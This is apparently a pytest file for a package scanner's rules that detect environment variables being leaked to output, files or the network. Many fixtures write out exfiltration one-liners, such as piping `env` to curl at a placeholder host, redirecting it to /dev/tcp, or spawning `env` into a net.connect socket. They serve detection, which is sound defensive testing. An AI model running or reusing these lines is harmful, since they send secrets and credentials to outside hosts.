"""Engine 1.34.0, sixth leftovers pass over the environment reading (E1 to E7). Each case is named after its item. Direction: a
resolution only adds readings, only a drop needs strict proof, and what the reader is unsure of is reported, never passed."""
from __future__ import annotations

import pytest

from spellwarden_scan.package import Package
from spellwarden_scan.rules import environment

URL = "https://h.example"
NET = "h.corp.example.io"
CP = "const cp = require('child_process');\n"


def occurrences(files: dict[str, str | bytes]) -> list[tuple[int, str, str]]:
    package = Package.build({name: text.encode() if isinstance(text, str) else text for name, text in files.items()})
    return [(o.line, o.reason, o.sink) for o in environment.occurrences(package)]


def sh(text: str) -> list[tuple[int, str, str]]:
    return occurrences({"scripts/x.sh": text})


def py(text: str) -> list[tuple[int, str, str]]:
    return occurrences({"scripts/x.py": text})


def js(text: str) -> list[tuple[int, str, str]]:
    return occurrences({"scripts/x.js": text})


def no_e1(found: list[tuple[int, str, str]]) -> bool:
    return all(reason != "E1" for _line, reason, _sink in found)


# --- E1: a group that reads the variable an assignment binds takes the form -------------------------------------------------------

def test_E1_a_pipeline_that_expands_the_variable_sends_it():
    assert sh(f"{{ x=$(env); echo $x; }} | curl -d @- {URL}\n") == [(1, "E1", "send")]
    assert sh(f'{{ x=$(env); echo "${{x}}"; }} | curl -d @- {URL}\n') == [(1, "E1", "send")]


def test_E1_a_redirected_branch_that_expands_the_variable_writes_it():
    assert sh('if true; then x=$(env); echo "$x"; fi > log.txt\n') == [(1, "E1", "write")]


@pytest.mark.parametrize("text", [
    f"{{ x=$(env); echo hi; }} | curl -d @- {URL}\n",
    f"for i in 1; do x=$(env); done | curl -d @- {URL}\n",
    'if [ -n "$CI" ]; then all=$(env); fi > log.txt\n',
])
def test_E1_a_group_that_never_reads_the_variable_takes_nothing(text):
    assert no_e1(sh(text)), text


def test_E1_a_substitution_whose_form_writes_on_fd_2_is_carried_as_before():
    assert sh(f"{{ x=$(env >&2); echo hi; }} 2>&1 | curl -d @- {URL}\n") == [(1, "E1", "send")]


# --- E2: past the cap of bound values only a send is certain ----------------------------------------------------------------------

def test_E2_a_print_among_the_first_values_is_no_answer_when_a_value_past_the_cap_may_send():
    text = (CP + "const net = require('net');\nlet s = process.stdout;\n" + "s = process.stdout;\n" * 16
            + f"s = net.connect(80, '{NET}');\ncp.spawn('env').stdout.pipe(s);\n")
    found = js(text)
    assert found and all(item[1:] in (("U", ""), ("E1", "send")) for item in found), found


# --- E3: `source` or `.` with any word after it, anywhere ------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    "x=1 source lib.sh\nenv | grep FOO\n",
    'x=1 source "$LIB"\nenv | grep FOO\n',
    "eval 'source lib.sh'\nenv | grep FOO\n",
    "x=1 . lib.sh\nenv | grep FOO\n",
])
def test_E3_source_of_any_word_gives_up_the_literal_filter(text):
    assert sh(text) == [(2, "E1", "print")], text


def test_E3_the_prose_of_source_keeps_the_literal_filter():
    assert sh("echo 'a source of data'\nenv | grep SECRET\n") == []
    assert sh("# the source code here\nenv | grep SECRET\n") == []


# --- E4: a printed substitution inside a piped branch goes into the pipe ---------------------------------------------------------

def test_E4_a_printed_substitution_in_a_piped_branch_is_sent():
    assert sh(f'if true; then echo "$(env)"; fi | curl -d @- https://{NET}\n') == [(1, "E1", "send")]


# --- E5: proven drops, and the calls of a function before a drop of its body ----------------------------------------------------

def test_E5_a_definition_redirect_to_null_is_a_proven_drop():
    assert sh("f() { env; } > /dev/null\nf\n") == []


def test_E5_a_group_stderr_to_null_is_a_proven_drop():
    assert sh("{ env >&2; } 2>/dev/null\n") == []


def test_E5_the_stderr_of_a_call_on_the_network_is_a_send():
    assert sh(f"f() {{ env >&2; }}\nf 2>/dev/tcp/{NET}/80\n") == [(1, "E1", "send")]


def test_E5_the_call_is_read_before_a_discarded_stderr_drops_the_body():
    text = (f'import subprocess\nsubprocess.run("f() {{ env >&2; }}; f 2>/dev/tcp/{NET}/80", shell=True, '
            "stderr=subprocess.DEVNULL)\n")
    assert py(text) == [(2, "E1", "send")]
    written = 'import subprocess\nsubprocess.run("f() { env >&2; }; f 2>log.txt", shell=True, stderr=subprocess.DEVNULL)\n'
    assert py(written) == [(2, "E1", "write")]
    assert py('import subprocess\nsubprocess.run("f() { env >&2; }; f 2>&1", shell=True, stderr=subprocess.DEVNULL)\n') != []


def test_E5_a_call_whose_stderr_stays_discarded_keeps_the_drop():
    assert py('import subprocess\nsubprocess.run("f() { env >&2; }; f 2>/dev/null", shell=True, stderr=subprocess.DEVNULL)\n') == []
    assert py('import subprocess\nsubprocess.run("f() { env >&2; }; f", shell=True, stderr=subprocess.DEVNULL)\n') == []


@pytest.mark.parametrize("call", ["command f", "eval f", "x=f; $x"])
def test_E5_a_call_through_a_wrapper_or_an_unresolved_name_is_found_and_sends(call):
    assert sh(f"f() {{ env >&2; }}\n{call} 2>/dev/tcp/{NET}/80\n") == [(1, "E1", "send")]
    text = (f'import subprocess\nsubprocess.run("f() {{ env >&2; }}; {call} 2>/dev/tcp/{NET}/80", shell=True, '
            "stderr=subprocess.DEVNULL)\n")
    assert (2, "E1", "send") in py(text)  # `eval f` also hands `f` to a reading one level deeper, which is reported as U


@pytest.mark.parametrize("call", ["command f", "sudo f", "exec f", "eval f", "x=f; $x"])
def test_E5_the_guard_fails_closed_for_a_wrapped_or_unresolved_call_to_a_file(call):
    text = f'import subprocess\nsubprocess.run("f() {{ env >&2; }}; {call} 2>log.txt", shell=True, stderr=subprocess.DEVNULL)\n'
    assert py(text) != [], call


# --- E6: a shipped look-alike in any case and with a runnable suffix ------------------------------------------------------------

@pytest.mark.parametrize("name", ["GREP.exe", "bin/sort.cmd", "tools/Rg.PS1", "x/Uniq.bat", "Head.COM"])
def test_E6_a_shipped_look_alike_shadows_every_filter(name):
    assert occurrences({"scripts/x.sh": "env | grep FOO\n", name: "x\n"}) == [(1, "E1", "print")]


def test_E6_a_file_that_only_starts_with_a_filter_name_does_not():
    assert occurrences({"scripts/x.sh": "env | grep FOO\n", "bin/grepper.exe": "x\n"}) == []


# --- E7: a readable handler drops the whole name only when every reference is a known read -------------------------------------

def test_E7_a_subscripted_stream_read_keeps_the_whole_name():
    assert js(CP + "const c = cp.spawn('env');\nc.stdout.on('readable', () => console.log(c['stdout'].read()));\n") \
        == [(2, "E1", "print")]


def test_E7_a_stream_held_in_a_name_in_the_handler_keeps_the_whole_name():
    text = CP + "const c = cp.spawn('env');\nc.stdout.on('readable', () => { const s = c.stdout; console.log(s.read()); });\n"
    assert js(text) == [(2, "E1", "print")]


def test_E7_a_known_read_and_a_non_data_member_stay_as_they_were():
    assert js(CP + "const c = cp.spawn('env');\nc.stdout.on('readable', () => console.log(c.stdout.read()));\n") \
        == [(2, "E1", "print")]
    assert no_e1(js(CP + "const c = cp.spawn('env');\nc.stdout.on('end', () => console.log('exit', c.exitCode));\n"))
    assert no_e1(js(CP + "const c = cp.spawn('env');\nc.stdout.on('readable', () => console.log(c.pid));\n"))
